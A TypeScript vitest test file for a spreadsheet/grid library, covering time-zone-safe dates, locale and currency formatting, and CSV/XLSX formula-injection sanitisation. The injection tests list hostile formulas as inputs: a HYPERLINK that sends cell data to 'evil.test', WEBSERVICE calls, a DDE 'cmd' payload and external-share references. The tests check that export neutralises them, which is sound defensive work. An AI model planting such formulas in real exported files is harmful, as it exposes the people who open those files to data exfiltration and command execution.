import { describe, expect, it } from 'vitest';
import {
  FormulaEngine,
  GridEngine,
  compileColumnFilter,
  computeSmartFill,
  exportToCSV,
  exportToXlsxBytes,
  exportWorkbookToXlsxBytes,
  formatCellValue,
  importFromCSV,
  importFromXlsx,
  serializeRangeToTSV,
  coercePastedValue,
  toISODate,
  type ColumnDef,
  type GridRow,
} from '../index.js';

// These hold in any time zone. Run the suite with TZ set to a few to be sure: CI does.

const row = (data: Record<string, unknown>): GridRow => ({ id: 1, data });
const dateCol: ColumnDef = { key: 'd', title: 'D', dataType: 'date' };
const localMidnight = new Date(2026, 6, 1);

describe('dates keep their calendar day', () => {
  const same: Array<[string, unknown]> = [
    ['a local midnight Date', localMidnight],
    ['a local late evening Date', new Date(2026, 6, 1, 23, 30)],
    ['a UTC midnight Date', new Date('2026-07-01')],
    ['a local midnight as JSON writes it', localMidnight.toJSON()],
    ['date text', '2026-07-01'],
    ['date and time text with no zone', '2026-07-01T00:00'],
    ['late date and time text with no zone', '2026-07-01 23:59:59'],
    ['UTC midnight text', '2026-07-01T00:00:00Z'],
    ['slash text', '7/1/2026'],
  ];
  for (const [name, value] of same) {
    it(`shows ${name} as the 1st`, () => {
      expect(formatCellValue(value, row({ d: value }), dateCol)).toBe('2026-07-01');
      expect(toISODate(value)).toBe('2026-07-01');
    });
  }

  it('leaves text that is not a date alone', () => {
    expect(formatCellValue('soon', row({}), dateCol)).toBe('soon');
    expect(toISODate('soon')).toBeNull();
    expect(toISODate(new Date(NaN))).toBeNull();
    expect(toISODate('2026-02-31')).toBeNull();
  });

  it('copies, exports and reads back the same day', async () => {
    const range = { start: { rowIndex: 0, colIndex: 0 }, end: { rowIndex: 0, colIndex: 0 } };
    expect(serializeRangeToTSV(range, () => localMidnight)).toBe('2026-07-01');
    const bytes = exportToXlsxBytes([row({ d: localMidnight })], [dateCol]);
    const back = await importFromXlsx(bytes, { headerRow: true });
    expect(back.sheets[0].rows[0].D).toBe('2026-07-01');
    expect(exportToCSV([row({ d: localMidnight })], [dateCol], { formatted: true })).toBe('D\r\n2026-07-01');
  });

  it('gives formulas the same day', () => {
    const fe = new FormulaEngine();
    const p = { getRawCellValue: () => localMidnight };
    expect(fe.evaluate('=DAY(A1)', p)).toBe(1);
    expect(fe.evaluate('=MONTH(A1)', p)).toBe(7);
    expect(fe.evaluate('=A1=DATE(2026,7,1)', p)).toBe(true);
  });

  it('filters a date column by day, whatever form the value has', () => {
    const f = (operator: string, value: unknown, cell: unknown, valueTo?: unknown) =>
      compileColumnFilter({ colKey: 'd', operator, value, valueTo } as never, dateCol)(row({ d: cell }));
    for (const [, cell] of same) {
      expect(f('equals', '2026-07-01', cell)).toBe(true);
      expect(f('notEquals', '2026-07-01', cell)).toBe(false);
      expect(f('gt', '2026-07-01', cell)).toBe(false);
      expect(f('gte', '2026-07-01', cell)).toBe(true);
      expect(f('lt', '2026-07-02', cell)).toBe(true);
      expect(f('between', '2026-07-01', cell, '2026-07-01')).toBe(true);
    }
  });

  it('fills a series of local dates forward from the right day', () => {
    const cells = [new Date(2026, 6, 1), new Date(2026, 6, 2)];
    const out = computeSmartFill(
      { start: { rowIndex: 0, colIndex: 0 }, end: { rowIndex: 1, colIndex: 0 } },
      { start: { rowIndex: 0, colIndex: 0 }, end: { rowIndex: 2, colIndex: 0 } },
      (r) => cells[r]
    );
    expect(toISODate(out.find((o) => o.rowIndex === 2)?.value)).toBe('2026-07-03');
  });

  it('keeps the day of a CSV date and time with no zone', () => {
    const { records } = importFromCSV('d\n2026-07-01 23:30\n2026-07-01 00:30\n', { inferTypes: true } as never);
    for (const r of records) expect(toISODate((r as Record<string, unknown>).d)).toBe('2026-07-01');
  });
});

describe('formula injection', () => {
  const col: ColumnDef = { key: 'x', title: 'X' };
  const formulaOf = async (text: string, options = {}) => {
    const bytes = exportWorkbookToXlsxBytes([{ name: 'S', rows: [row({ x: text })], columns: [col], ...options }]);
    const xml = new TextDecoder().decode(bytes);
    return xml.includes('<f>');
  };

  it('writes a formula that could reach outside the workbook as text', async () => {
    for (const bad of [
      '=HYPERLINK("http://evil.test?x="&A1,"Click")',
      '=WEBSERVICE("http://evil.test")',
      "=cmd|'/c calc'!A0",
      "='[http://evil.test/x.xlsx]S'!A1",
      "='\\\\evil\\share\\[x.xlsx]S'!A1",
      '=[1]S!A1',
      '=1+IF(TRUE,HYPERLINK("http://evil.test"),1)',
    ]) {
      expect(await formulaOf(bad), bad).toBe(false);
    }
  });

  it('keeps ordinary formulas live, and none at all when told to', async () => {
    expect(await formulaOf('=SUM(A1:A3)*2')).toBe(true);
    expect(await formulaOf('=SUM(A1:A3)*2', { formulas: 'none' })).toBe(false);
    expect(await formulaOf('=WEBSERVICE("http://ok.test")', { formulas: 'all' })).toBe(true);
  });

  it('shows the text of a formula it did not write', async () => {
    const bytes = exportToXlsxBytes([row({ x: '=WEBSERVICE("u")' })], [col]);
    expect((await importFromXlsx(bytes, { headerRow: true })).sheets[0].rows[0].X).toBe('=WEBSERVICE("u")');
  });

  it('guards CSV text by default, and leaves numbers alone', () => {
    const csv = (v: unknown, o = {}) => exportToCSV([row({ x: v })], [col], o).split('\r\n')[1];
    expect(csv('=1+1')).toBe("'=1+1");
    expect(csv('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(csv('+cmd')).toBe("'+cmd");
    expect(csv(-5)).toBe('-5');
    expect(csv('-5.25')).toBe('-5.25');
    expect(csv('=1+1', { sanitizeFormulas: false })).toBe('=1+1');
  });
});

describe('locale and currency', () => {
  const nb = (s: string) => s.replace(/[\u00a0\u202f]/g, ' ');
  const columns: ColumnDef[] = [
    { key: 'p', title: 'P', dataType: 'currency' },
    { key: 'n', title: 'N', dataType: 'number', decimals: 2 },
    { key: 'r', title: 'R', dataType: 'percent' },
    { key: 'd', title: 'D', dataType: 'date' },
    { key: 'u', title: 'U', dataType: 'currency', currency: 'USD' },
  ];
  const data = { id: 1, p: 1234.5, n: 1234.5, r: 0.125, d: '2026-07-01', u: 1 };
  const shown = (e: GridEngine) => columns.map((c) => nb(e.formatCellValue(e.getState().rawRows[0], c.key)));

  it('is unchanged when neither is set', () => {
    expect(shown(new GridEngine({ rows: [data], columns }))).toEqual(['$1,234.50', '1,234.50', '12.5%', '2026-07-01', '$1.00']);
  });

  it('applies to the whole grid, and a column can override it', () => {
    const e = new GridEngine({ rows: [data], columns, locale: 'de-DE', currency: 'EUR' });
    expect(shown(e)).toEqual(['1.234,50 €', '1.234,50', '12,5 %', '01.07.2026', '1,00 $']);
    e.setFormat({ locale: 'en-IE', currency: 'EUR' });
    expect(shown(e).slice(0, 4)).toEqual(['€1,234.50', '1,234.50', '12.5%', '01/07/2026']);
    e.setColumns([...columns]);
    expect(shown(e)[0]).toBe('€1,234.50');
    e.setFormat({});
    expect(shown(e)[0]).toBe('$1,234.50');
  });

  it('does not fail on a locale or currency that does not exist', () => {
    const e = new GridEngine({ rows: [data], columns, locale: 'not a locale', currency: 'NOPE!' });
    expect(() => shown(e)).not.toThrow();
  });

  it('reads typed and pasted numbers the way the locale writes them', () => {
    const de: ColumnDef = { key: 'n', title: 'N', dataType: 'number', locale: 'de-DE' };
    expect(coercePastedValue('1,5', de)).toBe(1.5);
    expect(coercePastedValue('1.234,56', de)).toBe(1234.56);
    expect(coercePastedValue('1.234', de)).toBe(1234);
    expect(coercePastedValue('1234.5', de)).toBe(1234.5);
    expect(coercePastedValue('-1.234.567,8', de)).toBe(-1234567.8);
    const fr: ColumnDef = { ...de, locale: 'fr-FR' };
    expect(coercePastedValue('1\u202f234,5', fr)).toBe(1234.5);
    const none: ColumnDef = { key: 'n', title: 'N', dataType: 'number' };
    expect(coercePastedValue('1,234.5', none)).toBe(1234.5);
  });
});
